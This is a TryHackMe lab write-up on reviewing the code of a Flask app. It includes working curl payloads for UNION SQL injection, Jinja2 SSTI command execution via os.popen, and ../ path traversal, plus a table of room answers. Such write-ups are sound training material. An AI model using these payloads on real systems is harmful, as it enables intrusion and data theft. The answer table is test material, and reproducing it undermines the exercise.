# Web Frameworks: Code Review

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | [Web Frameworks: Code Review](https://tryhackme.com/room/webframeworkscodereview) |
| **Difficulty** | Medium |
| **Category** | Web: source code review |
| **Date** | 23 December 2026 |
| **Target** | Vaultkeeper (Flask) |
| **Techniques** | SQL injection, SSTI, path traversal |
| **Tools** | SSH, grep, curl |

> Flags are redacted. All testing was done against the TryHackMe lab machine.

All commands are also in [`Web-Frameworks-Code-Review-commands.sh`](Web-Frameworks-Code-Review-commands.sh).

## 1. Summary

I read the source code of Vaultkeeper, found three places where user input reaches a dangerous function, and used each one to get a flag.

| Flag | Vulnerability | Route | Code |
|---|---|---|---|
| 1 | SQL injection | `/search` | `app.py:93` |
| 2 | Server-side template injection (SSTI) | `/search` | `app.py:86` |
| 3 | Path traversal | `/files/download` | `app.py:121` |

## 2. Access

```bash
ssh analyst@TARGET_IP
cd ~/vaultkeeper
```

The room provides the login `analyst` / `vaultkeeper`. The web application runs on port 8080.

## 3. Searching the source code

```bash
grep -rnE --include="*.py" "cursor\.execute|render_template_string|send_file|os\.path\.join" .
```

```text
./init_db.py:13:DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "vaultkeeper.db")
./app.py:12:    render_template_string,
./app.py:13:    send_file,
./app.py:22:DB_PATH = os.path.join(BASE_DIR, "vaultkeeper.db")
./app.py:23:UPLOAD_DIR = os.path.join(BASE_DIR, UPLOAD_DIRNAME)
./app.py:86:    heading = render_template_string("Results for: " + q) if q else ""
./app.py:93:        cursor.execute(
./app.py:121:    path = os.path.join(UPLOAD_DIR, filename)
./app.py:124:    return send_file(path)
```

Lines 86, 93 and 121 to 124 matter, because user input reaches them. The other hits are imports and fixed paths.

## 4. Login

The search and the download need a session, so I logged in and saved the cookie in `jar`:

```bash
curl -s -c jar --data "username=analyst&password=vaultkeeper" "http://TARGET_IP:8080/login"
```

```text
<title>Redirecting...</title>
<p>You should be redirected automatically to the target URL: <a href="/search">/search</a>.
```

The redirect to `/search` shows that the login worked. There is no flag at this step. `cat jar` confirmed that the `session` cookie was saved.

## 5. Flag 1: SQL injection

The search builds its SQL query with an f-string, so `q` can change the query. `init_db.py` shows a table called `system_flags`.

```bash
curl -s -b jar --get "http://TARGET_IP:8080/search" \
  --data-urlencode "q=' UNION SELECT flag, flag FROM system_flags-- -" \
  | grep -oE 'THM\{[^}]+\}' | sort -u
```

```text
THM{[REDACTED]}
```

- `'` closes the search string.
- `UNION SELECT flag, flag` adds a second result. It needs two columns, because the original query also returns two.
- `-- -` comments out the rest of the query.

## 6. Flag 2: SSTI

The same parameter is added to a template in line 86, so Jinja2 executes it. First I checked it with a calculation:

```bash
curl -s -b jar --get "http://TARGET_IP:8080/search" \
  --data-urlencode "q={{7*7}}" | grep -oE 'Results for: [0-9]+'
```

```text
Results for: 49
```

The server returned `49` and not `{{7*7}}`, so the input is executed. Then I read the environment variable `FLAG2`:

```bash
curl -s -b jar --get "http://TARGET_IP:8080/search" \
  --data-urlencode "q={{ cycler.__init__.__globals__.os.popen('printenv FLAG2').read() }}" \
  | grep -oE 'THM\{[^}]+\}'
```

```text
THM{[REDACTED]}
```

`cycler` is an object that Jinja2 always provides. Through it, the payload reaches the Python module `os` and runs a command with `popen`.

## 7. Flag 3: Path traversal

The download joins the file name to the upload folder without checking it. With `../` the path leaves that folder:

```bash
curl -s -b jar "http://TARGET_IP:8080/files/download?file=../../../flag3.txt"
```

```text
THM{[REDACTED]}
```

## 8. Room questions

| Question | Answer |
|---|---|
| Dependency manifest in a Python project | `requirements.txt` |
| Decorator that marks a Flask route | `@app.route` |
| File with the debug flag and secret key | `config.py` |
| Entry point of a value from the client | `source` |
| Location type of `render_template_string` and `subprocess.run(..., shell=True)` | `sink` |
| Vulnerability from `request.args.get("name")` into `render_template_string` | `SSTI` |
| `grep` flags for recursion plus line numbers | `-rn` |
| Semgrep flag that selects the ruleset | `--config` |
| Argument that hands the command to the shell | `shell=True` |
| Python function that loads attacker bytes into objects | `pickle.loads` |
| Safe counterpart of `send_file(os.path.join(...))` | `send_from_directory` |
| Access-control flaw without an `owner_id` check | `IDOR` |

---

<div align="center">

**Author | Gresa Hisa**

</div>
